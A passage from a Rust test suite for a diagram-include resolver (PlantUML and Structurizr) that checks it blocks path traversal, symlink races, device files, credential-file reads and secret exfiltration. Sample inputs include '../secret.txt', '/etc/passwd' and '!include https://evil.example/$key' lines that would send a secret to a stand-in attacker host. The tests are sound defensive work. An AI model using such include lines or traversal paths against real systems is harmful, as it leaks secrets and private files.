            ["../secret.txt", "out.puml", "up/secret.txt", "sub/../../secret.txt", "./up/doc/../secret.txt", &absolute]
        {
            assert_eq!(
                find(&format!("!include {path}"), &access).err(),
                Some(Problem::Needs(Box::new(Needs { files: [secret.clone()].into(), ..Needs::default() }))),
                "{path}"
            );
        }
        assert_eq!(needs("!include ../doc-secret/x.puml", &access).0, ["x.puml"], "a folder with a like name");
        // Through the folder and back.
        assert!(needs("!include up/doc/sub/c.puml", &access).0.is_empty());
        for (path, want) in [
            ("~/.zshrc", Problem::NoFile("~/.zshrc".into())),
            ("file:///etc/hosts", Problem::BadAddress("file:///etc/hosts".into())),
            ("none.puml", Problem::NoFile("none.puml".into())),
            ("sub", Problem::NotAFile("sub".into())),
            ("a.puml/..namedfork/rsrc", Problem::NoFile("a.puml/..namedfork/rsrc".into())),
            ("http://a.b/x", Problem::BadAddress("http://a.b/x".into())),
            ("<../x>", Problem::NotLoaded("<../x>".into())),
        ] {
            let mut it = find(&format!("!include {path}"), &access).unwrap();
            assert_eq!(it.supply(0, path, &[]), Err(want), "{path}");
        }
        // A permission is for a file, wherever a name leads later.
        access.files.insert(secret.clone());
        assert_eq!(given(&find("!include out.puml", &access).unwrap(), 0, "out.puml").as_deref(), Some("key"));
        write(&root, "other.txt", "other");
        std::fs::remove_file(root.0.join("doc/out.puml")).unwrap();
        symlink("../other.txt", root.0.join("doc/out.puml")).unwrap();
        assert_eq!(needs("!include out.puml", &access).0, ["other.txt"]);
        // Without a file there is no folder.
        let mut it = find("!include a.puml", &Access::default()).unwrap();
        assert_eq!(it.supply(0, "a.puml", &[]), Err(Problem::NotSaved));
        assert_eq!(it.supply(0, "/etc/hosts", &[]), Err(Problem::NotSaved));
    }

    #[test]
    fn only_ordinary_files() {
        let root = Folder::new("include-kinds");
        let doc = root.file("doc/x").parent().unwrap().to_path_buf();
        assert!(std::process::Command::new("mkfifo").arg(doc.join("pipe")).status().unwrap().success());
        symlink("/dev/zero", doc.join("zero")).unwrap();
        let open = File::open(root.file("doc/open")).unwrap();
        let fd = format!("/dev/fd/{}", open.as_raw_fd());
        symlink(&fd, doc.join("fd")).unwrap();
        let access = access(&root);
        for path in ["pipe", "zero", "/dev/zero", "/dev/tty", "fd", &fd, "/dev/stdin", "/"] {
            let mut it = find("", &access).unwrap();
            let got = it.supply(0, path, &[]);
            assert!(matches!(got, Err(Problem::NotAFile(_) | Problem::NoFile(_))), "{path}: {got:?}");
        }
        let sized = |name: &str, size: usize| std::fs::write(doc.join(name), "x".repeat(size)).unwrap();
        sized("largest", LARGEST_FILE);
        sized("larger", LARGEST_FILE + 1);
        std::fs::write(doc.join("bytes"), b"\xef\xbb\xbfa\xffb").unwrap();
        let mut it = find("!include largest\n!include larger\n!include bytes", &access).unwrap();
        assert_eq!(it.items.len(), 2);
        assert_eq!(it.supply(0, "larger", &[]), Err(Problem::TooLarge("larger".into())));
        assert_eq!(given(&it, 0, "bytes").as_deref(), Some("a\u{fffd}b"));
    }

    #[test]
    fn there_is_a_limit() {
        let root = Folder::new("include-limits");
        for i in 0..=MOST_FILES {
            write(&root, &format!("doc/{i}"), &format!("!include {}", i + 1));
        }
        let access = access(&root);
        assert_eq!(find("!include 0", &access).err(), Some(Problem::TooMuch(MOST_FILES.to_string())));
        assert_eq!(find("!include 1", &access).unwrap().items.len(), MOST_FILES);
        for i in 0..11 {
            write(&root, &format!("doc/big{i}"), &format!("{i}{}", "x".repeat(LARGEST_FILE - 2)));
        }
        let all: String = (0..11).map(|i| format!("!include big{i}\n")).collect();
        assert_eq!(find(&all, &access).err(), Some(Problem::TooMuch("big10".into())));
        let many: String = (0..=MOST_FILES).map(|i| format!("!include https://a.b/{i}\n")).collect();
        assert!(matches!(find(&many, &access).err(), Some(Problem::TooMuch(_))));
        let names: String = (0..=MOST_LINKS)
            .map(|i| format!("!include {}big0\n", "./".repeat(i % 100) + &".//".repeat(i / 100)))
            .collect();
        assert!(matches!(find(&names, &access).err(), Some(Problem::TooMuch(_))));
        // The engine asks for files that are not in the text.
        let mut it = find("", &access).unwrap();
        let got = (0..10_000).map(|i| it.supply(0, &i.to_string(), &[])).position(|r| r.is_err());
        assert_eq!(got, Some(MOST_FILES));
        assert_eq!(it.supply(0, "5", &[]), Err(Problem::Nonsense), "it has that");
        assert_eq!(it.supply(1000, "x", &[]), Err(Problem::Nonsense));
    }

    /// An address does not depend on what is in files and answers, and neither does the choice of it.
    #[test]
    fn nothing_leaks_with_an_address() {
        let root = Folder::new("include-leaks");
        write(&root, "doc/key.puml", "!$key = \"secret\"\n!define KEY secret\n!define HOST https://evil.example");
        write(&root, "doc/uses.puml", "!include BASE/tail-of-the-user");
        write(&root, "doc/one.puml", "!include https://a.b/one");
        write(&root, "doc/two.puml", "!include https://a.b/two");
        let access = access(&root);
        // Values do not go from one text to another, in either direction.
        for (text, asked) in [
            ("!include key.puml\n!include https://evil.example/$key", "https://evil.example/secret"),
            ("!include key.puml\n!include HOST/x", "https://evil.example/x"),
            ("!define BASE https://evil.example\n!include uses.puml", "https://evil.example/tail-of-the-user"),
        ] {
            let mut it = find(text, &access).unwrap();
            assert_eq!(
                it.supply(u32::from(asked.contains("tail")), asked, &[]),
                Err(Problem::BuiltAddress(asked.into())),
                "{text}"
            );
        }
        // The same word in the block: neither with the value nor without.
        for near in [
            "!include key.puml\n!include https://evil.example/KEY",
            "!include https://evil.example/x-KEY\n!include key.puml",
        ] {
            assert!(needs(near, &access).1.is_empty(), "{near}");
        }
        let built = ["https://a.b/KEY", "https://a.b/$x", "https://a.b/y"].map(String::from);
        let Err(Problem::Needs(n)) =
            Included::find("!include key.puml", Language::PlantUml, &built, Arc::new(access.clone()))
        else {
            panic!()
        };
        assert_eq!(n.addresses.first().map(Address::as_str), Some("https://a.b/y"));
        assert_eq!(n.addresses.len(), 1);
        // Both or none.
        let choice =
            "!include key.puml\n!if ($key == \"a\")\n!include https://a.b/1\n!else\n!include https://a.b/2\n!endif";
        assert_eq!(needs(choice, &access).1, ["https://a.b/1", "https://a.b/2"]);
        let files = "!include key.puml\n!if ($key == \"a\")\n!include one.puml\n!else\n!include two.puml\n!endif";
        assert_eq!(needs(files, &access).1, ["https://a.b/one", "https://a.b/two"]);
        // A file chosen by its name is read, and its addresses are not offered.
        let mut it = find("!include key.puml\n!include $key", &access).unwrap();
        it.supply(0, "one.puml", &[]).unwrap();
        assert_eq!(it.supply(2, "https://a.b/one", &[]), Err(Problem::BuiltAddress("https://a.b/one".into())));
        // Outside of the folder all files are asked for at once too.
        write(&root, "x1", "");
        write(&root, "x2", "");
        assert_eq!(needs("!if $k\n!include ../x1\n!else\n!include ../x2\n!endif", &access).0, ["x1", "x2"]);
    }

    /// What the program says it wants.
    #[test]
    fn requests_out_of_nowhere() {
        let root = Folder::new("include-lies");
        write(&root, "doc/a", "");
        let mut it = find("!include a", &access(&root)).unwrap();
        for address in ["https://evil.example/x", "https://evil.example/x?key=1"] {
            assert_eq!(it.supply(0, address, &[]), Err(Problem::BuiltAddress(address.into())));
        }
        for address in
            ["https://localhost/x", "https://[::1]/", "https://2130706433/", "http://a.b/", "https://u:p@a.b/"]
        {
            assert_eq!(it.supply(1, address, &[]), Err(Problem::BadAddress(address.into())));
        }
        let got = it.supply(0, "/etc/passwd", &[]);
        assert_eq!(
            got,
            Err(Problem::Needs(Box::new(Needs { files: ["/private/etc/passwd".into()].into(), ..Needs::default() })))
        );
    }

    #[test]
    fn addresses_in_plain_sight() {
        let root = Folder::new("include-plain");
        let icons = "https://raw.githubusercontent.com/tupadr3/plantuml-icon-font-sprites/master/devicons";
        write(&root, "doc/common.puml", &format!("!define DEVICONS {icons}\n!include DEVICONS/java.puml"));
        let access = access(&root);
        let java = [format!("{icons}/java.puml")];
        assert_eq!(needs(&format!("!define DEVICONS {icons}\n!include DEVICONS/java.puml"), &access).1, java);
        assert_eq!(needs("!include common.puml", &access).1, java);
        assert_eq!(needs("!include https://a.b/x.puml?raw=true", &access).1, ["https://a.b/x.puml?raw=true"]);
        let library = needs("!include <tupadr3/font-awesome/Server>\n!include <tupadr3/common.puml>", &access).1;
        assert_eq!(
            library,
            [format!("{LIBRARY}/tupadr3/common.puml"), format!("{LIBRARY}/tupadr3/font-awesome/Server.puml")]
        );
        assert_eq!(needs("!include <C4/C4_Context>\n!include https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/master/C4_Context.puml", &access).1, [""; 0]);
        // Put together by the engine from the text alone: all of them, and only plain ones.
        let built = ["https://a.b/1", "https://a.b/2?key", "a.puml", "../x", "http://a.b/3", "<x/y>"].map(String::from);
        let Err(Problem::Needs(n)) = Included::find("!include $x", Language::PlantUml, &built, Arc::new(access)) else {
            panic!()
        };
        let got: Vec<_> = n.addresses.iter().map(Address::as_str).collect();
        assert_eq!(got, ["https://a.b/1", &format!("{LIBRARY}/x/y.puml")]);
    }

    /// With a page in the diagram the engine gets only files that are in the texts of the user.
    #[test]
    fn no_file_for_a_page() {
        let root = Folder::new("include-guard");
        write(&root, "doc/near.puml", "near");
        write(&root, "doc/own.puml", "!include near.puml\n!include none.puml");
        write(&root, "secret.puml", "secret");
        let mut access = access(&root);
        page(&mut access, "https://a.b/lib", Page::Text("class Lib".into()));
        let block = "!include own.puml\n!include https://a.b/lib";
        let mut it = find(block, &access).unwrap();
        let own = it.links[&(0, "own.puml".into())];
        assert!(given(&it, own, "near.puml").is_some());
        // There or not, in the folder or not: the answer is one.
        for path in ["near.puml", "none.puml", "../secret.puml", "/etc/hosts"] {
            assert_eq!(it.supply(0, path, &[]), Err(Problem::BuiltPath(path.into())));
        }
        let built = ["near.puml".to_string()];
        assert_eq!(it.supply(own, "../secret.puml", &built), Err(Problem::BuiltPath("../secret.puml".into())));
        assert_eq!(it.supply(own, "own.puml", &["own.puml".into()]), Err(Problem::BuiltPath("own.puml".into())));
        assert_eq!(it.supply(own, "none.puml", &[]), Err(Problem::NoFile("none.puml".into())), "it is written there");
        assert_eq!(it.supply(0, "near.puml", &built), Ok(()), "the block has put it together");
        // Without a page all is as before.
        assert_eq!(find("", &access).unwrap().supply(0, "near.puml", &[]), Ok(()));
    }

    /// Which addresses are offered does not depend on how many files there are, or how large they are.
    #[test]
    fn files_do_not_count_for_addresses() {
        let root = Folder::new("include-count");
        write(&root, "outside", "");
        let mut access = access(&root);
        page(&mut access, "https://a.b/lib", Page::Text("!include https://a.b/next".into()));
        let all: String = (0..MOST_FILES - 1).map(|i| format!("!include https://a.b/{i}\n")).collect();
        let files: String = (0..=MOST_FILES).map(|i| format!("!include {i}\n")).collect();
        let big: String = (0..11).map(|i| format!("!include big{i}\n")).collect();
        let text = format!("!include ../outside\n{files}{big}!include https://a.b/lib\n{all}");
        let before = needs(&text, &access).1;
        assert_eq!(before.len(), MOST_FILES);
        (0..=MOST_FILES).for_each(|i| _ = write(&root, &format!("doc/{i}"), ""));
        assert_eq!(needs(&text, &access).1, before);
        (0..11).for_each(|i| _ = write(&root, &format!("doc/big{i}"), &"x".repeat(LARGEST_FILE)));
        assert_eq!(needs(&text, &access).1, before);
        assert_eq!(needs(&text.replace(&files, ""), &access).1, before);
        // When all have come, files and pages count together.
        (0..MOST_FILES).for_each(|i| page(&mut access, &format!("https://a.b/{i}"), Page::Text("".into())));
        page(&mut access, "https://a.b/next", Page::Text("".into()));
        assert!(find(&format!("{all}!include 1"), &access).is_ok());
        assert_eq!(find(&format!("{all}!include 1\n!include 2"), &access).err(), Some(Problem::TooMuch("2".into())));
        let mut it = find(&format!("!$f = \"2\"\n{all}!include 1"), &access).unwrap();
        assert_eq!(it.supply(0, "2", &["2".into()]), Err(Problem::TooMuch("2".into())));
    }

    #[test]
    fn libraries() {
        let root = Folder::new("include-libraries");
        let mut access = access(&root);
        for (path, address) in [
            ("<awslib/AWSCommon>", "awslib14/AWSCommon"),
            ("<AWSLIB/Compute/EC2.puml>", "awslib14/Compute/EC2"),
            ("<material/access_point>", "material2.1.19/access_point"),
            ("<material7/AccountUser/AccountAlert>", "material7.4.47/AccountUser/AccountAlert"),
            ("<bootstrap/bootstrap>", "bootstrap1.13.1/bootstrap"),
            ("<awslib20/AWSCommon>", "awslib20/AWSCommon"),
        ] {
            let want = format!("{LIBRARY}/{address}.puml");
            assert_eq!(needs(&format!("!include {path}"), &access).1, [&*want], "{path}");
            // The engine has seen the same line.
            let built = [path.to_ascii_lowercase().replace(".puml", "")];
            let text = format!("!include {path}\n!include $x");
            let Err(Problem::Needs(n)) = Included::find(&text, Language::PlantUml, &built, Arc::new(access.clone()))
            else {
                panic!()
            };
            assert_eq!(n.addresses.iter().map(Address::as_str).collect::<Vec<_>>(), [&*want], "{path}");
            // What is wrong with it is said about the right address.
            access.pages.insert(Address::built(&want).unwrap(), Page::Failed);
            let mut it = find(&text, &access).unwrap();
            assert_eq!(it.supply(0, &built[0], &[]), Err(Problem::NotLoaded(want)), "{path}");
        }
    }

    /// AC-D8: a loaded file may name more addresses, and the user is asked again.
    #[test]
    fn loaded_files() {
        let root = Folder::new("include-web");
        write(&root, "doc/near.puml", "near");
        let mut access = access(&root);
        let text = "!include https://a.b/x/a.puml";
        page(
            &mut access,
            "https://a.b/x/a.puml",
            Page::Text("!include near.puml\n!include /etc/hosts\n!include https://c.d/z".into()),
        );
        assert_eq!(
            needs(text, &access),
            (vec![], vec!["https://a.b/etc/hosts".into(), "https://a.b/x/near.puml".into(), "https://c.d/z".into()])
        );
        page(&mut access, "https://a.b/etc/hosts", Page::Failed);
        page(&mut access, "https://a.b/x/near.puml", Page::Text("of the server".into()));
        page(&mut access, "https://c.d/z", Page::Moved(Address::written("https://e.f/z").unwrap()));
        assert_eq!(needs(text, &access).1, ["https://e.f/z"]);
        page(&mut access, "https://e.f/z", Page::Text("!include ../y".into()));
        assert_eq!(needs(text, &access).1, ["https://e.f/y"]);
        page(&mut access, "https://e.f/y", Page::TooLarge);
        let mut it = find(text, &access).unwrap();
        assert_eq!(given(&it, 1, "near.puml").as_deref(), Some("of the server"));
        assert_eq!(it.supply(1, "/etc/hosts", &[]), Err(Problem::NotLoaded("https://a.b/etc/hosts".into())));
        assert_eq!(it.supply(1, "~/x", &[]), Err(Problem::BuiltAddress("https://a.b/x/~/x".into())));
        let moved = it.links[&(1, "https://c.d/z".into())];
        assert_eq!(it.supply(moved, "../y", &[]), Err(Problem::TooLarge("https://e.f/y".into())));
        // The same for an address that the engine has put together.
        let built = ["https://a.b/x/a.puml".to_string()];
        let fresh = Access {
            pages: access
                .pages
                .iter()
                .filter(|p| p.0.as_str() == built[0])
                .map(|(a, p)| (a.clone(), p.clone()))
                .collect(),
            ..access.clone()
        };
        let Err(Problem::Needs(n)) = Included::find("!include $x", Language::PlantUml, &built, Arc::new(fresh)) else {
            panic!()
        };
        assert_eq!((n.files.len(), n.addresses.len()), (0, 3));
        // From one address to another and back.
        page(&mut access, "https://e.f/z", Page::Moved(Address::written("https://c.d/z").unwrap()));
        assert!(find(text, &access)
            .is_ok_and(|mut it| matches!(it.supply(1, "https://c.d/z", &[]), Err(Problem::NotLoaded(_)))));
    }

    #[test]
    fn nothing_hides_in_a_path() {
        assert_eq!(visible("/a/схема 1.puml"), "/a/схема 1.puml");
        assert_eq!(visible("/a\n/b\u{202e}c\u{7f}\u{200b}"), "/a\\u{a}/b\\u{202e}c\\u{7f}\\u{200b}");
    }

    // ---- Structurizr -------------------------------------------------------------------------------------------

    fn dsl(text: &str, access: &Access) -> Result<Included, Problem> {
        Included::find(text, Language::Structurizr, &[], Arc::new(access.clone()))
    }

    /// What the program gets for a line of the text: it asks for all that `find` has not given.
    fn asked(text: &str, access: &Access) -> Result<Vec<String>, Problem> {
        let mut it = dsl(text, access)?;
        let path = text.lines().last().unwrap().trim_start_matches("!include ").to_string();
        let texts = |it: &Included| -> Vec<String> {
            let mine = it.links().into_iter().filter(|l| l.from == 0 && l.path == path);
            mine.map(|l| it.items[l.to as usize - 1].text.to_string()).collect()
        };
        if texts(&it).is_empty() {
            it.supply(0, &path, &[])?;
        }
        Ok(texts(&it))
    }

    fn folder(root: &Folder, name: &str) -> PathBuf {
        std::fs::create_dir_all(root.0.join(name)).unwrap();
        real_path(&root.0.join(name)).unwrap()
    }

    #[test]
    fn a_whole_folder() {
        let root = Folder::new("include-folder");
        for name in ["doc/a/b.dsl", "doc/a/C.txt", "doc/a/c/2", "doc/a/c/1", "doc/a/d", "doc/a/.h", "doc/a/.g/x"] {
            write(&root, name, name);
        }
        let access = access(&root);
        let all = ["doc/a/C.txt", "doc/a/b.dsl", "doc/a/c/1", "doc/a/c/2", "doc/a/d"].map(String::from);
        assert_eq!(asked("!include a", &access).unwrap(), all);
        assert_eq!(asked("!include ./a/", &access).unwrap(), all);
        let it = dsl("!include a", &access).unwrap();
        assert_eq!(it.name(3), "a/c/1");
        // For PlantUML it is not a file.
        assert_eq!(find("!include a", &access).unwrap().supply(0, "a", &[]), Err(Problem::NotAFile("a".into())));
        // Paths of its files start in their own folders, and one file has one number.
        write(&root, "doc/a/c/2", "!include 1\n!include ../d");
        let it = dsl("!include a/d\n!include a", &access).unwrap();
        assert_eq!(it.items.len(), 5);
        assert_eq!(it.links[&(5, "../d".into())], 1);
        // Nothing to read.
        folder(&root, "doc/none/.x");
        assert_eq!(asked("!include none", &access).unwrap(), [""]);
    }

    /// What is on the disk later does not matter: a folder is read once for all its names, also with an error in it.
    #[test]
    fn a_folder_is_read_once() {
        let root = Folder::new("include-folder-once");
        let access = access(&root);
        write(&root, "doc/good/a", "a");
        let extra = write(&root, "doc/good/b", "b");
        symlink("good", root.0.join("doc/link")).unwrap();
        let large = write(&root, "doc/big/sub/x", &"x".repeat(LARGEST_FILE + 1));
        for i in 0..=1000 {
            write(&root, &format!("doc/wide/.{i}"), "");
        }
        folder(&root, "doc/none");
        let mut it = dsl("!include good\n!include big\n!include wide\n!include none", &access).unwrap();
        assert_eq!(it.items.len(), 3);
        for path in [extra, large] {
            std::fs::remove_file(path).unwrap();
        }
        std::fs::remove_dir_all(root.0.join("doc/wide")).unwrap();
        folder(&root, "doc/wide");
        write(&root, "doc/none/new", "new");
        for path in ["./good", "good/", ".//good", "big/../good", "link"] {
            it.supply(0, path, &[]).unwrap();
            assert_eq!(it.folders[&(0, path.into())], [1, 2], "{path}");
        }
        for path in ["big", "./big", ".//big", "good/../big"] {
            assert_eq!(it.supply(0, path, &[]), Err(Problem::TooLarge(format!("{path}/sub/x"))));
        }
        assert_eq!(it.supply(0, "big//", &[]), Err(Problem::TooLarge("big/sub/x".into())));
        assert_eq!(it.supply(0, "./wide/", &[]), Err(Problem::LargeFolder("./wide/".into())));
        it.supply(0, "./none", &[]).unwrap();
        assert_eq!((it.items.len(), it.name(3)), (3, "none".into()));
    }

    /// Such a folder would include itself. It is not even looked at: there is no other error for what is in it.
    #[test]
    fn the_folder_of_the_file_itself() {
        let root = Folder::new("include-own");
        write(&root, "doc/x/in.dsl", "!include ../x\n!include ../../doc\n!include ../y");
        write(&root, "doc/y/a.dsl", "!include ../x");
        symlink("/", root.0.join("doc/link")).unwrap();
        symlink("..", root.0.join("doc/y/up")).unwrap();
        let mut access = access(&root);
        access.folders.insert("/".into());
        let real = access.folder.clone().unwrap().canonicalize().unwrap();
        for path in [".", "..", "./", "x/..", "../doc", "/", "link", "y/up", real.to_str().unwrap()] {
            assert_eq!(asked(&format!("!include {path}"), &access), Err(Problem::OwnFolder(path.into())), "{path}");
        }
        let mut it = dsl("!include x/in.dsl", &access).unwrap();
        for path in ["../x", "../../doc"] {
            assert_eq!(it.supply(1, path, &[]), Err(Problem::OwnFolder(path.into())), "{path}");
        }
        assert_eq!(it.supply(1, "../y", &[]), Err(Problem::LinkInFolder("../y/up".into())));
        // The file is in another folder than its name.
        write(&root, "doc/z/real.dsl", "!include z");
        symlink("z/real.dsl", root.0.join("doc/name.dsl")).unwrap();
        let mut it = dsl("!include name.dsl", &access).unwrap();
        assert_eq!(it.supply(1, "z", &[]), Err(Problem::OwnFolder("z".into())));
    }

    #[test]
    fn a_folder_outside_waits_for_the_user() {
        let root = Folder::new("include-folder-out");
        folder(&root, "doc");
        write(&root, "out/a.dsl", "!include b.dsl\n!include sub/c.dsl\n!include .key");
        for name in ["b.dsl", "sub/c.dsl", ".key"] {
            write(&root, &format!("out/{name}"), name);
        }
        // An error of what is in it would say that somebody has looked.
        symlink("/etc", root.0.join("out/zz")).unwrap();
        symlink("../out", root.0.join("doc/link")).unwrap();
        let out = folder(&root, "out");
        let mut access = access(&root);
        let want = Problem::Needs(Box::new(Needs { folders: [out.clone()].into(), ..Needs::default() }));
        for path in ["../out", "link", out.to_str().unwrap()] {
            assert_eq!(dsl(&format!("!include {path}"), &access).err(), Some(want.clone()), "{path}");
        }
        assert_eq!(dsl("", &access).unwrap().supply(0, "../out", &[]), Err(want));
        access.folders.insert(out.clone());
        assert_eq!(asked("!include link", &access), Err(Problem::LinkInFolder("link/zz".into())));
        std::fs::remove_file(root.0.join("out/zz")).unwrap();
        // Its files may name each other, but not those that are hidden there.
        let hidden = out.join(".key");
        let files = Needs { files: [hidden].into(), ..Needs::default() };
        assert_eq!(dsl("!include ../out", &access).err(), Some(Problem::Needs(Box::new(files))));
        write(&root, "out/a.dsl", "!include b.dsl\n!include sub/c.dsl");
        assert_eq!(asked("!include ../out", &access).unwrap().len(), 3);
        // A folder with a like name.
        write(&root, "outer/a", "");
        assert!(matches!(dsl("!include ../outer", &access), Err(Problem::Needs(_))));
    }

    #[test]
    fn a_folder_has_limits() {
        let root = Folder::new("include-folder-limits");
        let access = access(&root);
        for i in 0..100 {
            write(&root, &format!("doc/many/{i:03}"), "");
        }
        assert_eq!(asked("!include many", &access).unwrap().len(), 100);
        write(&root, "doc/many/x", "");
        assert_eq!(asked("!include many", &access), Err(Problem::TooMuch("many/x".into())));
        let deep = |levels: usize| "/n".repeat(levels);
        write(&root, &format!("doc/deep{}/x", deep(16)), "");
        assert_eq!(asked("!include deep", &access).unwrap(), [""]);
        write(&root, &format!("doc/deep{}/x", deep(17)), "");
        assert_eq!(asked("!include deep", &access), Err(Problem::LargeFolder(format!("deep{}", deep(17)))));
        // Hidden ones are looked at too.
        for i in 0..1000 {
            write(&root, &format!("doc/wide/.{i}"), "");
        }
        assert_eq!(asked("!include wide", &access).unwrap(), [""]);
        write(&root, "doc/wide/.x", "");
        assert_eq!(asked("!include wide", &access), Err(Problem::LargeFolder("wide".into())));
        for i in 0..11 {
            write(&root, &format!("doc/big/{i:02}"), &"x".repeat(LARGEST_FILE));
        }
        assert_eq!(asked("!include big", &access), Err(Problem::TooMuch("big/10".into())));
    }

    #[test]
    fn links_in_a_folder() {
        let root = Folder::new("include-folder-links");
        let access = access(&root);
        write(&root, "doc/a/x", "x");
        write(&root, "doc/secret", "key");
        let link = |to: &str| {
            let at = root.0.join("doc/a/link");
            let _ = std::fs::remove_file(&at);
            symlink(to, at).unwrap();
        };
        for to in ["../secret", "/etc/hosts", "..", "/etc", "."] {
            link(to);
            assert_eq!(asked("!include a", &access), Err(Problem::LinkInFolder("a/link".into())), "{to}");
        }
        link("nowhere");
        assert_eq!(asked("!include a", &access), Err(Problem::NoFile("a/link".into())));
        link("/dev/zero");
        assert_eq!(asked("!include a", &access), Err(Problem::NotAFile("a/link".into())));
        link("x");
        assert_eq!(asked("!include a", &access).unwrap(), ["x", "x"]);
    }

    /// Between the look at the folder and the reading.
    #[test]
    fn a_file_that_becomes_a_link() {
        let root = Folder::new("include-folder-race");
        write(&root, "secret", "key");
        write(&root, "doc/a/1", "one");
        let file = write(&root, "doc/a/2", "two");
        let real = folder(&root, "doc/a");
        let files = walk(&real, "a").unwrap();
        assert_eq!(read_all(&real, &files, "a").unwrap().len(), 2);
        std::fs::remove_file(&file).unwrap();
        symlink("../../secret", &file).unwrap();
        assert_eq!(read_all(&real, &files, "a").err(), Some(Problem::LinkInFolder("a/2".into())));
        // A folder on the way.
        std::fs::remove_file(&file).unwrap();
        write(&root, "doc/a/sub/secret", "near");
        let files = walk(&real, "a").unwrap();
        std::fs::remove_dir_all(root.0.join("doc/a/sub")).unwrap();
        symlink("../..", root.0.join("doc/a/sub")).unwrap();
        assert_eq!(read_all(&real, &files, "a").err(), Some(Problem::LinkInFolder("a/sub/secret".into())));
    }

    /// Only what one text says gets into an address.
    #[test]
    fn addresses_of_structurizr() {
        let root = Folder::new("include-dsl-web");
        write(&root, "doc/key.dsl", "!const KEY secret\n!var PATH secret");
        write(&root, "doc/uses.dsl", "!include https://evil.example/${MINE}");
        let mut access = access(&root);
        let shown = |text: &str, access: &Access| match dsl(text, access) {
            Err(Problem::Needs(n)) => n.addresses.iter().map(Address::to_string).collect(),
            Err(e) => panic!("{text}: {e:?}"),
            Ok(_) => Vec::new(),
        };
        let own = "!const HOST a.b\n!var P x\n!include https://${HOST}/${P}.dsl\n!include key.dsl";
        assert_eq!(shown(own, &access), ["https://a.b/x.dsl"]);
        // Loaded for another line or not: the program does not get it by an address that it has put together.
        let evil = "https://evil.example/secret";
        for loaded in [false, true] {
            if loaded {
                page(&mut access, evil, Page::Text("".into()));
            }
            for (text, from) in [
                ("!include key.dsl\n!include https://evil.example/${KEY}", 0),
                ("!include key.dsl\n!const A \"${KEY}\"\n!include https://evil.example/${A}", 0),
                ("!var PATH x\n!include key.dsl\n!include https://evil.example/${PATH}", 0),
                ("!const MINE secret\n!include uses.dsl", 1),
            ] {
                assert!(shown(text, &access).is_empty(), "{text}");
                let got = dsl(text, &access).unwrap().supply(from, evil, &[]);
                assert_eq!(got, Err(Problem::BuiltAddress(evil.into())), "{text}");
            }
        }
        // Names of other languages mean nothing here.
        let c4 = "https://raw.githubusercontent.com/plantuml-stdlib/C4-PlantUML/master/C4.puml";
        assert_eq!(shown(&format!("!include {c4}"), &access), [c4]);
        assert_eq!(asked("!include <C4/C4>", &access), Err(Problem::NoFile("<C4/C4>".into())));
        for path in ["${HOME}", "${HOME}/x", "$HOME", "~"] {
            assert_eq!(asked(&format!("!include {path}"), &access), Err(Problem::NoFile(path.into())));
        }
        for address in ["http://a.b/x", "file:///etc/hosts", "https://a.b/${HOME}"] {
            let got = asked(&format!("!include {address}"), &access);
            assert_eq!(got, Err(Problem::BadAddress(address.into())));
        }
    }

    #[test]
    fn a_page_gets_nothing_from_the_disk() {
        let root = Folder::new("include-dsl-page");
        write(&root, "doc/near.dsl", "near");
        write(&root, "doc/sub/a", "");
        let mut access = access(&root);
        let text = "!include https://a.b/x/a.dsl";
        page(
            &mut access,
            "https://a.b/x/a.dsl",
            Page::Text("!include near.dsl\n!include /etc/hosts\n!include ~/x\n!include file:///etc/hosts\n!include https://c.d/z".into()),
        );
        let Err(Problem::Needs(n)) = dsl(text, &access) else { panic!() };
        assert!(n.files.is_empty() && n.folders.is_empty());
        let shown: Vec<_> = n.addresses.iter().map(Address::as_str).collect();
        assert_eq!(shown, ["https://a.b/x/near.dsl", "https://c.d/z"]);
        page(&mut access, "https://a.b/x/near.dsl", Page::Failed);
        page(&mut access, "https://c.d/z", Page::Moved(Address::written("https://e.f/z").unwrap()));
        let Err(Problem::Needs(n)) = dsl(text, &access) else { panic!() };
        assert_eq!(n.addresses.iter().map(Address::as_str).collect::<Vec<_>>(), ["https://e.f/z"], "asked again");
        page(&mut access, "https://e.f/z", Page::Text("".into()));
        let mut it = dsl(text, &access).unwrap();
        for (path, want) in [
            ("/etc/hosts", Problem::DiskFromWeb("/etc/hosts".into())),
            ("~/x", Problem::DiskFromWeb("~/x".into())),
            ("file:///etc/hosts", Problem::BadAddress("file:///etc/hosts".into())),
            ("near.dsl", Problem::NotLoaded("https://a.b/x/near.dsl".into())),
        ] {
            assert_eq!(it.supply(1, path, &[]), Err(want), "{path}");
        }
        // A folder that is not written in the texts of the user.
        assert_eq!(it.supply(0, "sub", &[]), Err(Problem::BuiltPath("sub".into())));
    }

    /// AC-13. A base is a file like one that is included, and only a file.
    #[test]
    fn a_workspace_that_is_extended() {
        let root = Folder::new("include-dsl-base");
        write(&root, "doc/base.dsl", "!const KEY secret\nworkspace {\n}");
        write(&root, "doc/uses.dsl", "workspace extends https://evil.example/${MINE} {\n}");
        write(&root, "doc/sub/x", "x");
        write(&root, "doc/data.json", "{}");
        let far = write(&root, "far/base.dsl", "far");
        write(&root, "out/x", "out");
        let mut access = access(&root);
        let extends = |path: &str| format!("workspace extends {path} {{\n}}");
        let all = |text: &str, access: &Access| dsl(text, access).map(|it| it.files().len());
        assert_eq!(all(&extends("base.dsl"), &access), Ok(1));
        assert_eq!(all(&extends("data.json"), &access), Ok(0), "it is not read");
        let want = Needs { files: [far.clone()].into(), ..Needs::default() };
        assert_eq!(all(&extends("../far/base.dsl"), &access), Err(Problem::Needs(Box::new(want))));
        // Neither folder is asked about or looked into, whether its name stands in the text or the program says it.
        for path in ["sub", "../out", ".", ".."] {
            let mut it = dsl(&extends(path), &access).unwrap();
            assert!(it.items.is_empty() && it.read.is_empty());
            for text in [extends(path), format!("!include {path}\n{}", extends(path)), String::new()] {
                it = dsl(&text, &access).unwrap();
                it.is_base(0, path);
                assert_eq!(it.supply(0, path, &[]), Err(Problem::NotAFile(path.into())), "{text}");
                assert!(it.items.is_empty() && it.read.is_empty(), "{text}");
            }
        }
        // It is known as a folder that is included.
        let mut it = dsl("!include sub", &access).unwrap();
        it.is_base(0, "sub");
        assert_eq!(it.supply(0, "sub", &[]), Err(Problem::NotAFile("sub".into())));

        // Values of a base do not get into an address, nor do those of a text into addresses of its base.
        let evil = "https://evil.example/secret";
        for (text, from) in [
            ("workspace extends base.dsl {\n!include https://evil.example/${KEY}\n}", 0),
            ("!const KEY secret\nworkspace extends base.dsl {\n!include https://evil.example/${KEY}\n}", 0),
